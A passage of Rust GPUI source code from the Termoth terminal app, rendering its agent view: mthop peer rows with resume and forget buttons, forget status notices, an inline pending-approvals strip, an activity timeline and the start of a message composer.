        .children(render_peer_place(theme, peer, model, actions))
        .children(render_account_resume(theme, peer, model, actions));

    // Without the builder GPUI also drops a tooltip already up or about to show.
    if !model.dialog_open {
        row = row.tooltip(text_tooltip(theme, details));
    }

    if let Some(action) = peer_action(peer, model.resuming.is_some()) {
        let on_press = Rc::clone(&actions.on_press_peer);
        let on_click = Rc::clone(&actions.on_click_peer);
        let on_blur = Rc::clone(&actions.on_blur_composer);
        let hover_bg = srgb(0x23, 0x25, 0x28);
        row = row
            .cursor_pointer()
            .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                cx.stop_propagation();
                on_blur(window, cx);
                on_press(action, window, cx);
            })
            .on_click(move |_, window, cx| {
                cx.stop_propagation();
                on_click(action, window, cx);
            })
            // Also guards the row's `Forget…`, which has its own only without this one.
            .child(steady_press());
        if !selected {
            row = row.hover(move |s| s.bg(hover_bg));
        }
    }
    row
}

/// The second line of a row: where a click goes, or why it goes nowhere. Every row of a daemon
/// that places peers has it. A row still grows or shrinks when a refresh adds or drops the
/// "no one online" line above this one.
fn render_peer_place(
    theme: &TermothTheme,
    peer: &AgentPeerItem,
    model: &AgentViewModel,
    actions: &AgentViewActions,
) -> Option<Div> {
    let (cap_font, _, _) = caption_font(theme);
    // The arrow stays when the title is cut.
    let (text, mark, color): (SharedString, Option<&str>, Hsla) = match &peer.link {
        PeerLink::Unknown => return None,
        PeerLink::InPane { title, .. } => (
            format!("Go to {title}").into(),
            Some("↵"),
            theme.colors.texto,
        ),
        PeerLink::NotHere => ("In a pane not open here".into(), None, theme.colors.apagado),
        PeerLink::Outside => ("Outside Termoth".into(), None, theme.colors.apagado),
        PeerLink::Closed => ("Closed".into(), None, theme.colors.apagado),
        PeerLink::Resumable if model.resuming == Some(peer.key) => {
            ("Opening…".into(), None, theme.colors.apagado)
        }
        // One resume at a time.
        PeerLink::Resumable if model.resuming.is_some() => {
            ("Resume in a new tab".into(), None, theme.colors.apagado)
        }
        PeerLink::Resumable => ("Resume in a new tab".into(), Some("↵"), theme.colors.texto),
        PeerLink::Unresumable(why) => (
            format!("Closed · {}", resume_refusal_text(*why)).into(),
            None,
            theme.colors.apagado,
        ),
    };
    let forget = (model.can_forget && peer.forgettable).then(|| {
        let in_flight = model
            .forgetting
            .as_ref()
            .is_some_and(|plan| plan.includes(peer.key));
        let label = if in_flight {
            "Forgetting…"
        } else {
            "Forget…"
        };
        // Not the session being opened.
        let enabled = model.forgetting.is_none() && model.resuming != Some(peer.key);
        let button = forget_button(
            theme,
            SharedString::from(format!("agent-view-forget-{}", peer.key)),
            label.into(),
            enabled.then(|| vec![peer.key]),
            &actions.on_ask_forget,
            actions,
        );
        let guarded_by_row = peer_action(peer, model.resuming.is_some()).is_some();
        button.children((enabled && !guarded_by_row).then(steady_press))
    });
    Some(
        div()
            .w_full()
            .h(px(18.0))
            .pl(px(13.0))
            .flex()
            .flex_row()
            .items_center()
            .justify_between()
            .gap(px(6.0))
            .child(
                div()
                    .flex_1()
                    .min_w(px(0.0))
                    .flex()
                    .flex_row()
                    .gap(px(4.0))
                    .font(cap_font)
                    .text_size(px(10.5))
                    .line_height(px(14.0))
                    .text_color(color)
                    .child(div().min_w(px(0.0)).truncate().child(text))
                    .children(mark.map(|mark| div().flex_shrink_0().child(mark))),
            )
            .children(forget),
    )
}

/// Whether a closed session's row offers another account: one that can be resumed, of a tool
/// `mthop` has accounts for.
#[must_use]
pub fn offers_account_resume(peer: &AgentPeerItem) -> bool {
    peer.link == PeerLink::Resumable
        && matches!(
            peer.agent
                .as_deref()
                .and_then(CodingAgent::from_process_name),
            Some(CodingAgent::Claude | CodingAgent::Antigravity)
        )
}

/// The third line of such a row. `Resume` itself stays one click on the row.
fn render_account_resume(
    theme: &TermothTheme,
    peer: &AgentPeerItem,
    model: &AgentViewModel,
    actions: &AgentViewActions,
) -> Option<Div> {
    if !model.offer_account_resume || !offers_account_resume(peer) {
        return None;
    }
    // The arrow names the key that does it from the selected row.
    let label = if model.peer_cursor == Some(peer.key) {
        "Resume on another account… →"
    } else {
        "Resume on another account…"
    };
    let choose = model.resuming.is_none().then(|| {
        let on_choose = Rc::clone(&actions.on_choose_account);
        let request = MthopResumeRequest {
            key: peer.key,
            last_used_at_ms: peer.last_used_at_ms,
        };
        Rc::new(move |window: &mut Window, cx: &mut App| on_choose(request, window, cx)) as UiAction
    });
    Some(
        div()
            .w_full()
            .h(px(18.0))
            .pl(px(13.0))
            .flex()
            .flex_row()
            .child(row_button(
                theme,
                SharedString::from(format!("agent-view-account-{}", peer.key)),
                label.into(),
                choose,
                actions,
            )),
    )
}

/// Disabled, and dimmed, without `keys`.
fn forget_button(
    theme: &TermothTheme,
    id: SharedString,
    label: SharedString,
    keys: Option<Vec<u64>>,
    on_ask: &UiCallback<Vec<u64>>,
    actions: &AgentViewActions,
) -> Stateful<Div> {
    let action = keys.map(|keys| {
        let on_ask = Rc::clone(on_ask);
        Rc::new(move |window: &mut Window, cx: &mut App| on_ask(keys.clone(), window, cx))
            as UiAction
    });
    row_button(theme, id, label, action, actions)
}

/// A small button inside a peer row. Disabled, and dimmed, without an `action`.
fn row_button(
    theme: &TermothTheme,
    id: SharedString,
    label: SharedString,
    action: Option<UiAction>,
    actions: &AgentViewActions,
) -> Stateful<Div> {
    let (cap_font, _, _) = caption_font(theme);
    let button = div()
        .id(id)
        .h(px(18.0))
        .px(px(6.0))
        .flex_shrink_0()
        .flex()
        .items_center()
        .rounded(px(4.0))
        .bg(theme.colors.carvao)
        .border_1()
        .border_color(overlay_hairline(theme))
        .font(cap_font)
        .text_size(px(10.5))
        .line_height(px(13.0))
        .child(label);
    let Some(action) = action else {
        // The press must not reach the row under it, which may resume this very session.
        return button
            .text_color(theme.colors.apagado)
            .on_mouse_down(MouseButton::Left, |_, _, cx| cx.stop_propagation());
    };
    let on_blur = Rc::clone(&actions.on_blur_composer);
    let hover_bg = theme.colors.papel.alpha(0.10);
    let hover_fg = theme.colors.papel;
    button
        .text_color(theme.colors.texto)
        .cursor_pointer()
        .hover(move |s| s.bg(hover_bg).text_color(hover_fg))
        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
            cx.stop_propagation();
            on_blur(window, cx);
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            action(window, cx);
        })
}

/// A forget that needs nothing from the person, said inside the section header so that no row
/// moves: while it runs, and once all of it was done.
fn render_peer_confirmation(theme: &TermothTheme, model: &AgentViewModel) -> Option<AnyElement> {
    let (said, tooltip, done) = if let Some(plan) = &model.forgetting {
        let (sentence, name) = plan.progress();
        let said = match name {
            Some(name) => format!("Forgetting {name}…"),
            None => sentence.clone(),
        };
        let tooltip = std::iter::once(sentence)
            .chain(name.map(str::to_owned))
            .collect();
        (said, tooltip, false)
    } else {
        let report = model
            .peer_report
            .as_ref()
            .filter(|report| report.leaves_by_itself())?;
        let ForgetSummary { line, tooltip } = report.summary();
        (line, tooltip, true)
    };
    let tooltip: Vec<SharedString> = tooltip.into_iter().map(SharedString::from).collect();
    let (cap_font, _, _) = caption_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);
    let mut confirmation = div()
        .id("agent-view-peer-confirmation")
        .flex_1()
        .min_w(px(0.0))
        .flex()
        .flex_row()
        .items_center()
        .gap(px(4.0))
        .font(cap_font)
        .text_size(px(10.5))
        .line_height(px(14.0))
        .text_color(theme.colors.apagado)
        // The mono face has the glyph.
        .children(done.then(|| div().flex_shrink_0().font(metric_font).child("✓")))
        .child(div().min_w(px(0.0)).truncate().child(said));
    if !model.dialog_open {
        confirmation = confirmation.tooltip(text_tooltip(theme, tooltip));
    }
    if !done || theme.source.reduced_motion {
        return Some(confirmation.into_any_element());
    }
    let fading = model.peer_report_fading;
    let id = if fading {
        "agent-view-peer-confirmation-out"
    } else {
        "agent-view-peer-confirmation-in"
    };
    Some(
        confirmation
            .with_animation(
                id,
                Animation::new(theme.motion.surface).with_easing(ease_out_quint()),
                move |el, t| el.opacity(if fading { 1.0 - t } else { t }),
            )
            .into_any_element(),
    )
}

/// A forget that did not all go through, under the header until dismissed: inline error text,
/// never a box that reads as a field. Three lines at most, whole in the tooltip.
fn render_peer_report(
    theme: &TermothTheme,
    model: &AgentViewModel,
    report: &ForgetReport,
    actions: &AgentViewActions,
) -> Stateful<Div> {
    let (label_font, _, _) = ui_label_font(theme);
    let ForgetSummary { line, tooltip } = report.summary();
    let tooltip: Vec<SharedString> = tooltip.into_iter().map(SharedString::from).collect();
    let hover_fg = theme.colors.papel;
    let dismiss = Rc::clone(&actions.on_dismiss_peer_report);
    let dismiss = div()
        .id("agent-view-peer-report-dismiss")
        .flex_shrink_0()
        .w(px(20.0))
        .h(px(20.0))
        // Centred on the first line.
        .mt(px(-2.0))
        .flex()
        .items_center()
        .justify_center()
        .text_color(theme.colors.apagado)
        .cursor_pointer()
        .hover(move |s| s.text_color(hover_fg))
        .on_mouse_down(MouseButton::Left, |_, _, cx| {
            cx.stop_propagation();
        })
        .on_click(move |_, window, cx| {
            cx.stop_propagation();
            dismiss(window, cx);
        })
        .child("×");
    let mut notice = div()
        .id("agent-view-peer-report")
        .w_full()
        .flex_shrink_0()
        .pl(px(PEER_TEXT_INSET_PX))
        // The rows' right column.
        .pr(px(ROW_BORDER_PX + 8.0))
        .py(px(2.0))
        .flex()
        .flex_row()
        .items_start()
        .gap(px(6.0))
        .font(label_font)
        .text_size(px(12.0))
        .line_height(px(16.0))
        .text_color(theme.colors.erro)
        .child(
            div()
                .flex_1()
                .min_w(px(0.0))
                .line_clamp(3)
                .text_ellipsis()
                .child(SharedString::from(line)),
        )
        .child(dismiss);
    // Holds the names and reasons the line has no room for.
    if !model.dialog_open {
        notice = notice.tooltip(text_tooltip(theme, tooltip));
    }
    notice
}

fn mthop_empty_text(bus: Option<MthopBusState>) -> SharedString {
    match bus {
        Some(MthopBusState::NotFound) => {
            "No mthop bus found. mthop is the local message bus between coding agents, installed separately.".into()
        }
        Some(MthopBusState::Ready) => "No peers yet. Agents appear here when they join mthop.".into(),
        Some(MthopBusState::UnsupportedVersion { found, expected }) => format!(
            "The installed mthop uses bus version {found}; this Termoth reads version {expected}. Update whichever is older."
        )
        .into(),
        Some(MthopBusState::Unreadable) => "The mthop bus can't be read right now.".into(),
        None => "No active mthop peers".into(),
    }
}

/// Stacked so the command and its button fit the narrowest roster.
fn render_mthop_install(theme: &TermothTheme, copied: bool, actions: &AgentViewActions) -> Div {
    let (metric_font, _, _) = mono_metric_font(theme);
    let on_copy = Rc::clone(&actions.on_copy_mthop_command);
    div()
        .flex()
        .flex_col()
        .items_start()
        .gap(px(6.0))
        .child(
            div()
                .font(metric_font)
                .text_color(theme.colors.texto)
                .child(MTHOP_INSTALL_COMMAND),
        )
        .child(
            copy_command_button(theme, "agent-view-copy-mthop-cmd", copied).on_click(
                move |_, window, cx| {
                    cx.stop_propagation();
                    on_copy(window, cx);
                },
            ),
        )
}

fn render_wide_roster_column(
    theme: &TermothTheme,
    model: &AgentViewModel,
    text_system: &WindowTextSystem,
    border: &PanelBorder,
    scroll_handle: &ScrollHandle,
    actions: &AgentViewActions,
) -> Div {
    let (sessions_section, peers_section) = render_roster_sections(
        theme,
        model,
        border.width,
        text_system,
        scroll_handle,
        actions,
    );
    let scroll_list = div()
        .id("agent-view-roster-scroll")
        .size_full()
        .min_h(px(0.0))
        .overflow_y_scroll()
        .track_scroll(scroll_handle)
        .p(px(10.0))
        .flex()
        .flex_col()
        .gap(px(12.0))
        .child(sessions_section)
        .child(peers_section);

    div()
        .w(px(border.width))
        .h_full()
        .min_h(px(0.0))
        .flex_shrink_0()
        .bg(theme.colors.carvao)
        .border_r_1()
        .border_color(chrome_hairline(theme))
        .overflow_hidden()
        .child(scroll_list)
}

fn render_inline_approvals_strip(
    theme: &TermothTheme,
    approvals: &[AsksHubAskItem],
    content_width: f32,
    stream_scroll_handle: &ScrollHandle,
    actions: &AgentViewActions,
) -> Option<(Div, Option<Div>)> {
    let resolvable_items: Vec<&AsksHubAskItem> =
        approvals.iter().filter(|item| item.resolvable).collect();
    if resolvable_items.is_empty() {
        return None;
    }

    let (label_font, label_size, label_lh) = ui_label_font(theme);
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);

    let narrow = content_width.is_finite() && content_width < NARROW_LAYOUT_WIDTH_PX;
    let any_escalated = resolvable_items
        .iter()
        .any(|item| is_ask_escalated(item.priority, item.risk_level));
    let header_accent = if any_escalated {
        theme.colors.erro
    } else {
        theme.colors.cursor
    };

    let subtle_hover_bg = theme.colors.papel.alpha(0.10);
    let subtle_hover_fg = theme.colors.papel;

    let hub_label = if narrow {
        SharedString::from("Hub")
    } else {
        SharedString::from(format!("Open in Hub ({})", format_primary_shortcut("J")))
    };

    let on_open_hub_hdr = Rc::clone(&actions.on_open_asks_hub);
    let on_blur_hub_hdr = Rc::clone(&actions.on_blur_composer);
    let mut strip = div()
        .w_full()
        .flex_shrink_0()
        .flex()
        .flex_col()
        .gap(px(6.0))
        .child(
            div()
                .w_full()
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .gap(px(8.0))
                .child(
                    div()
                        .min_w(px(0.0))
                        .flex()
                        .flex_row()
                        .items_center()
                        .gap(px(6.0))
                        .overflow_hidden()
                        .child(
                            div()
                                .w(px(6.0))
                                .h(px(6.0))
                                .flex_shrink_0()
                                .rounded(theme.geometry.radius_pill)
                                .bg(header_accent),
                        )
                        .child(
                            div()
                                .truncate()
                                .font(cap_font.clone())
                                .text_size(px(10.5))
                                .line_height(px(14.0))
                                .text_color(header_accent)
                                .child("PENDING APPROVALS"),
                        )
                        .child(
                            div()
                                .flex_shrink_0()
                                .px(px(5.0))
                                .py(px(1.0))
                                .rounded(theme.geometry.radius_compact)
                                .bg(header_accent.alpha(0.15))
                                .border_1()
                                .border_color(header_accent.alpha(0.38))
                                .font(metric_font)
                                .text_size(px(10.5))
                                .line_height(px(13.0))
                                .text_color(header_accent)
                                .child(SharedString::from(resolvable_items.len().to_string())),
                        ),
                )
                .child(
                    div()
                        .id("agent-view-inline-open-hub")
                        .h(px(22.0))
                        .px(px(7.0))
                        .flex_shrink_0()
                        .flex()
                        .items_center()
                        .justify_center()
                        .rounded(px(4.0))
                        .bg(theme.colors.carvao)
                        .border_1()
                        .border_color(overlay_hairline(theme))
                        .font(cap_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(13.0))
                        .text_color(theme.colors.texto)
                        .cursor_pointer()
                        .hover(move |s| s.bg(subtle_hover_bg).text_color(subtle_hover_fg))
                        .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                            cx.stop_propagation();
                            on_blur_hub_hdr(window, cx);
                        })
                        .on_click(move |_, window, cx| {
                            cx.stop_propagation();
                            on_open_hub_hdr(window, cx);
                        })
                        .child(hub_label),
                ),
        );

    let mut decision_bar = None;
    for item in resolvable_items {
        // Stable unique element identity keyed strictly on source + ask_id (never list index).
        let item_key = ask_item_key(item);
        let escalated = is_ask_escalated(item.priority, item.risk_level);
        let rail_accent = if escalated {
            theme.colors.erro
        } else {
            theme.colors.cursor
        };

        let mut content = div()
            .flex_1()
            .min_w(px(0.0))
            .p(px(10.0))
            .flex()
            .flex_col()
            .gap(px(6.0))
            .child(render_ask_meta_badges(theme, item))
            .child(
                div()
                    .w_full()
                    .font(label_font.clone())
                    .text_size(label_size)
                    .line_height(label_lh)
                    .text_color(theme.colors.papel)
                    .child(
                        div()
                            .w_full()
                            .text_ellipsis()
                            .line_clamp(2)
                            .child(item.title.clone()),
                    ),
            );

        if !item.reason.is_empty() {
            let lines = if item.expanded { OPEN_REASON_LINES } else { 3 };
            content = content.child(render_reason(theme, item, lines));
        }

        if item.expanded {
            content = content.child(render_ask_expanded(
                theme,
                item,
                "agent-view",
                156.0,
                stream_scroll_handle,
            ));
        } else if !item.summary_detail.is_empty() {
            content = content.child(render_preview_with_notice(
                theme,
                render_ask_summary_preview(theme, &item.summary_detail, 1),
                item.summary_detail.clone(),
                item.payload_may_be_truncated,
            ));
        }

        let primary_actions = render_cas_action_buttons(
            theme,
            item,
            "agent-view",
            true,
            Rc::clone(&actions.on_approve_ask),
            Rc::clone(&actions.on_toggle_inspect_ask),
            Rc::clone(&actions.on_deny_ask),
        );

        let mut secondary_actions = div().flex().flex_row().items_center().gap(px(6.0));
        if let Some(pane_id) = item.pane_id {
            let on_jump = Rc::clone(&actions.on_jump_to_pane);
            let on_blur_jump = Rc::clone(&actions.on_blur_composer);
            secondary_actions = secondary_actions.child(
                div()
                    .id(SharedString::from(format!(
                        "agent-view-approval-jump-{item_key}"
                    )))
                    .w(px(78.0))
                    .h(px(24.0))
                    .flex_shrink_0()
                    .flex()
                    .items_center()
                    .justify_center()
                    .rounded(px(5.0))
                    .bg(theme.colors.noite)
                    .border_1()
                    .border_color(overlay_hairline(theme))
                    .font(cap_font.clone())
                    .text_size(cap_size)
                    .line_height(cap_lh)
                    .text_color(theme.colors.texto)
                    .cursor_pointer()
                    .hover(move |s| s.bg(subtle_hover_bg).text_color(subtle_hover_fg))
                    .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                        cx.stop_propagation();
                        on_blur_jump(window, cx);
                    })
                    .on_click(move |_, window, cx| {
                        cx.stop_propagation();
                        on_jump(pane_id, window, cx);
                    })
                    .child("Open pane ↵"),
            );
        }

        let action_row = div()
            .w_full()
            .pt(px(2.0))
            .flex()
            .flex_row()
            .items_center()
            .justify_between()
            .gap(px(8.0))
            .child(primary_actions)
            .child(secondary_actions);
        // An expanded card can outgrow the stream, so its buttons stay under it.
        if item.expanded {
            decision_bar = Some(render_decision_bar(
                theme,
                item,
                ExactSurface::AgentView,
                action_row,
                None,
                false,
            ));
        } else {
            content = content.child(action_row);
        }

        strip = strip.child(
            div()
                .id(SharedString::from(format!(
                    "agent-view-approval-card-{item_key}"
                )))
                .w_full()
                .flex_shrink_0()
                .flex()
                .flex_row()
                .overflow_hidden()
                .rounded(theme.geometry.radius_control)
                .bg(theme.colors.carvao)
                .border_1()
                .border_color(if escalated {
                    theme.colors.erro.alpha(0.36)
                } else {
                    theme.colors.cursor.alpha(0.32)
                })
                .child(div().w(px(2.0)).flex_shrink_0().bg(rail_accent))
                .child(content),
        );
    }

    Some((strip, decision_bar))
}

fn render_timeline_section(
    theme: &TermothTheme,
    model: &AgentViewModel,
    actions: &AgentViewActions,
) -> Div {
    let (label_font, label_size, label_lh) = ui_label_font(theme);
    let (body_font, body_size, body_lh) = ui_body_font(theme);
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let (metric_font, metric_size, metric_lh) = mono_metric_font(theme);

    let row_hover_bg = srgb(0x18, 0x1a, 0x1d);
    let ghost_hover_bg = theme.colors.papel.alpha(0.10);
    let ghost_hover_fg = theme.colors.papel;

    let mut header_left = div().flex().flex_row().items_center().gap(px(6.0)).child(
        div()
            .font(cap_font.clone())
            .text_size(px(10.5))
            .line_height(px(14.0))
            .text_color(theme.colors.apagado)
            .child("ACTIVITY TIMELINE"),
    );

    if let Some(filter_label) = model.timeline_filter_label.as_ref() {
        header_left = header_left.child(
            div()
                .max_w(px(160.0))
                .truncate()
                .px(px(5.0))
                .py(px(1.0))
                .rounded(theme.geometry.radius_compact)
                .bg(theme.colors.asa.alpha(0.14))
                .border_1()
                .border_color(theme.colors.asa.alpha(0.38))
                .font(metric_font.clone())
                .text_size(px(10.0))
                .line_height(px(13.0))
                .text_color(theme.colors.luz)
                .child(SharedString::from(format!("pane: {filter_label}"))),
        );
    }

    let mut section = div()
        .w_full()
        .flex_shrink_0()
        .flex()
        .flex_col()
        .gap(px(6.0))
        .child(
            div()
                .w_full()
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .gap(px(8.0))
                .child(header_left)
                .child(
                    div()
                        .font(metric_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.apagado)
                        .child(SharedString::from(format!(
                            "{} {}",
                            model.timeline.len(),
                            plural_noun(model.timeline.len(), "event", "events")
                        ))),
                ),
        );

    if model.timeline.is_empty() {
        let mut empty = div()
            .w_full()
            .flex_shrink_0()
            .py(px(36.0))
            .px(px(16.0))
            .flex()
            .flex_col()
            .items_center()
            .justify_center()
            .gap(px(5.0))
            .child(
                div()
                    .font(label_font)
                    .text_size(label_size)
                    .line_height(label_lh)
                    .text_color(theme.colors.papel)
                    .child("No agent activity recorded yet"),
            )
            .child(
                div()
                    .font(body_font)
                    .text_size(body_size)
                    .line_height(body_lh)
                    .text_color(theme.colors.apagado)
                    .text_center()
                    .child(
                        "Hook executions, approvals, and session events stream here automatically.",
                    ),
            );

        if model.timeline_filter_pane.is_some() {
            let on_clear = Rc::clone(&actions.on_set_timeline_filter);
            let on_blur_clear = Rc::clone(&actions.on_blur_composer);
            empty = empty.child(
                div()
                    .id("agent-view-clear-empty-filter")
                    .mt(px(4.0))
                    .h(px(24.0))
                    .px(px(10.0))
                    .flex()
                    .items_center()
                    .justify_center()
                    .rounded(px(5.0))
                    .bg(theme.colors.carvao)
                    .border_1()
                    .border_color(overlay_hairline(theme))
                    .font(cap_font)
                    .text_size(cap_size)
                    .line_height(cap_lh)
                    .text_color(theme.colors.texto)
                    .cursor_pointer()
                    .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
                    .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                        cx.stop_propagation();
                        on_blur_clear(window, cx);
                    })
                    .on_click(move |_, window, cx| {
                        cx.stop_propagation();
                        on_clear(None, window, cx);
                    })
                    .child("Show all panes"),
            );
        }

        return section.child(empty);
    }

    for (idx, item) in model.timeline.iter().enumerate() {
        let rail_color = timeline_rail_color(theme, item);
        let row_key = if item.event_id.is_empty() {
            format!("anon-{}-{idx}", item.timestamp_ms)
        } else {
            format!("id-{}-{idx}", item.event_id)
        };
        let expandable = !item.event_id.is_empty() && !item.detail.trim().is_empty();

        let mut left_meta = div()
            .flex_1()
            .min_w(px(0.0))
            .flex()
            .flex_row()
            .items_center()
            .gap(px(6.0))
            .overflow_hidden()
            .child(
                div()
                    .flex_shrink_0()
                    .px(px(5.0))
                    .py(px(1.0))
                    .rounded(theme.geometry.radius_compact)
                    .bg(theme.colors.carvao)
                    .border_1()
                    .border_color(chrome_hairline(theme))
                    .font(metric_font.clone())
                    .text_size(px(10.0))
                    .line_height(px(13.0))
                    .text_color(rail_color)
                    .child(actor_label(item.actor)),
            );

        if !item.kind.trim().is_empty() {
            left_meta = left_meta.child(
                div()
                    .max_w(px(110.0))
                    .flex_shrink_0()
                    .overflow_hidden()
                    .px(px(5.0))
                    .py(px(1.0))
                    .rounded(theme.geometry.radius_compact)
                    .bg(theme.colors.noite)
                    .border_1()
                    .border_color(chrome_hairline(theme))
                    .font(metric_font.clone())
                    .text_size(px(10.0))
                    .line_height(px(13.0))
                    .text_color(theme.colors.apagado)
                    .child(div().min_w(px(0.0)).truncate().child(item.kind.clone())),
            );
        }

        if let Some(origin) = item.diff_origin {
            left_meta = left_meta.child(
                div()
                    .flex_shrink_0()
                    .px(px(5.0))
                    .py(px(1.0))
                    .rounded(theme.geometry.radius_compact)
                    .bg(theme.colors.asa.alpha(0.14))
                    .border_1()
                    .border_color(theme.colors.asa.alpha(0.36))
                    .font(metric_font.clone())
                    .text_size(px(10.0))
                    .line_height(px(13.0))
                    .text_color(theme.colors.luz)
                    .child(diff_origin_label(origin)),
            );
        }

        left_meta = left_meta.child(
            div()
                .flex_1()
                .min_w(px(0.0))
                .truncate()
                .font(body_font.clone())
                .text_size(px(12.5))
                .line_height(px(17.0))
                .text_color(theme.colors.texto)
                .child(if item.summary.is_empty() {
                    SharedString::from("(no summary)")
                } else {
                    item.summary.clone()
                }),
        );

        let mut right_meta = div()
            .flex_shrink_0()
            .flex()
            .flex_row()
            .items_center()
            .gap(px(6.0));

        if let Some(pane_id) = item.pane_id {
            let pane_label = item
                .pane_label
                .clone()
                .unwrap_or_else(|| SharedString::from(format!("{pane_id}")));
            let on_jump = Rc::clone(&actions.on_jump_to_pane);
            let on_blur_jump = Rc::clone(&actions.on_blur_composer);
            right_meta = right_meta.child(
                div()
                    .id(SharedString::from(format!("agent-view-tl-jump-{row_key}")))
                    .max_w(px(110.0))
                    .h(px(19.0))
                    .px(px(6.0))
                    .flex_shrink_0()
                    .flex()
                    .items_center()
                    .rounded(theme.geometry.radius_compact)
                    .bg(theme.colors.carvao)
                    .border_1()
                    .border_color(chrome_hairline(theme))
                    .font(cap_font.clone())
                    .text_size(px(10.5))
                    .line_height(px(13.0))
                    .text_color(theme.colors.texto)
                    .cursor_pointer()
                    .hover(move |s| s.bg(ghost_hover_bg).text_color(ghost_hover_fg))
                    .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                        cx.stop_propagation();
                        on_blur_jump(window, cx);
                    })
                    .on_click(move |_, window, cx| {
                        cx.stop_propagation();
                        on_jump(pane_id, window, cx);
                    })
                    .child(div().truncate().child(pane_label)),
            );
        }

        right_meta = right_meta.child(
            div()
                .flex_shrink_0()
                .font(metric_font.clone())
                .text_size(px(10.5))
                .line_height(px(14.0))
                .text_color(theme.colors.apagado)
                .child(format_hook_timing(item.timestamp_ms, None)),
        );

        let mut row_body = div()
            .flex_1()
            .min_w(px(0.0))
            .pl(px(10.0))
            .pr(px(6.0))
            .py(px(6.0))
            .flex()
            .flex_col()
            .gap(px(5.0))
            .child(
                div()
                    .w_full()
                    .flex()
                    .flex_row()
                    .items_center()
                    .justify_between()
                    .gap(px(8.0))
                    .child(left_meta)
                    .child(right_meta),
            );

        if item.expanded && !item.detail.trim().is_empty() {
            let on_blur_detail = Rc::clone(&actions.on_blur_composer);
            let mut detail_box = div()
                .id(SharedString::from(format!(
                    "agent-view-tl-detail-{row_key}"
                )))
                .w_full()
                .flex_shrink_0()
                .max_h(px(140.0))
                .overflow_y_scroll()
                .p(px(8.0))
                .rounded(px(5.0))
                .bg(theme.colors.carvao)
                .border_1()
                .border_color(chrome_hairline(theme))
                .flex()
                .flex_col()
                .gap(px(2.0))
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_blur_detail(window, cx);
                });

            let total_lines = item.detail.split('\n').count();
            for line in item.detail.split('\n').take(MAX_INSPECT_LINES) {
                detail_box = detail_box.child(
                    div()
                        .w_full()
                        .min_w(px(0.0))
                        .flex_shrink_0()
                        .font(metric_font.clone())
                        .text_size(metric_size)
                        .line_height(metric_lh)
                        .text_color(theme.colors.texto)
                        .child(SharedString::from(if line.is_empty() {
                            " ".to_owned()
                        } else {
                            line.to_owned()
                        })),
                );
            }

            if total_lines > MAX_INSPECT_LINES {
                detail_box = detail_box.child(
                    div()
                        .w_full()
                        .flex_shrink_0()
                        .mt(px(2.0))
                        .px(px(6.0))
                        .py(px(4.0))
                        .rounded(px(4.0))
                        .bg(theme.colors.cursor.alpha(0.10))
                        .border_1()
                        .border_color(theme.colors.cursor.alpha(0.32))
                        .font(cap_font.clone())
                        .text_size(px(10.5))
                        .line_height(px(14.0))
                        .text_color(theme.colors.cursor)
                        .child(SharedString::from(format!(
                            "Showing {MAX_INSPECT_LINES} of {total_lines} lines"
                        ))),
                );
            }

            row_body = row_body.child(detail_box);
        }

        // Flat `2px` left vertical rail (editorial stream separation, zero heavy boxed cards).
        let mut row = div()
            .id(SharedString::from(format!("agent-view-tl-row-{row_key}")))
            .w_full()
            .flex_shrink_0()
            .flex()
            .flex_row()
            .rounded_r(px(4.0))
            .child(div().w(px(2.0)).flex_shrink_0().bg(rail_color))
            .child(row_body);

        if expandable {
            let event_id = item.event_id.clone();
            let on_toggle = Rc::clone(&actions.on_toggle_timeline_event);
            let on_blur_row = Rc::clone(&actions.on_blur_composer);
            row = row
                .cursor_pointer()
                .hover(move |s| s.bg(row_hover_bg))
                .on_mouse_down(MouseButton::Left, move |_, window, cx| {
                    cx.stop_propagation();
                    on_blur_row(window, cx);
                })
                .on_click(move |_, window, cx| {
                    cx.stop_propagation();
                    on_toggle(event_id.clone(), window, cx);
                });
        }

        section = section.child(row);
    }

    section
}

fn render_bottom_composer(
    theme: &TermothTheme,
    model: &AgentViewModel,
    content_width: f32,
    actions: &AgentViewActions,
) -> Div {
    let (cap_font, cap_size, cap_lh) = caption_font(theme);
    let (metric_font, _, _) = mono_metric_font(theme);
    let input_font = mono_font(FontWeight::NORMAL);

    let ultra_compact =
        content_width.is_finite() && content_width < ULTRA_COMPACT_COMPOSER_WIDTH_PX;
    let has_target = model.composer_target_pane.is_some();
    let input_enabled = has_target && model.daemon_connected && model.redactor_available;
    let ghost_hover_bg = theme.colors.papel.alpha(0.08);
    let ghost_hover_fg = theme.colors.papel;
    let send_hover_bg = theme.colors.dobra;

    let target_chip = match model.composer_target_label.as_ref() {
        Some(label) => div()
            .max_w(if ultra_compact { px(96.0) } else { px(136.0) })
            .h(px(24.0))
            .px(px(7.0))
            .flex_shrink_0()
            .flex()
            .flex_row()
            .items_center()
            .gap(px(4.0))
            .rounded(px(5.0))
            .bg(theme.colors.noite)
            .border_1()
            .border_color(chrome_hairline(theme))
            .font(metric_font.clone())
            .text_size(px(11.0))
            .line_height(px(14.0))
            .child(
                div()
                    .flex_shrink_0()
                    .text_color(theme.colors.asa)
                    .child("→"),
            )
            .child(
                div()
                    .truncate()
                    .text_color(theme.colors.texto)
                    .child(label.clone()),
            ),
        None => div()
            .h(px(24.0))
            .px(px(7.0))
            .flex_shrink_0()
            .flex()
            .items_center()
            .rounded(px(5.0))
            .bg(theme.colors.noite)
            .border_1()
            .border_color(chrome_hairline(theme))
            .font(metric_font)
            .text_size(px(11.0))
            .line_height(px(14.0))
            .text_color(theme.colors.apagado)
            .child("No active pane"),
    };

    let caret = div()
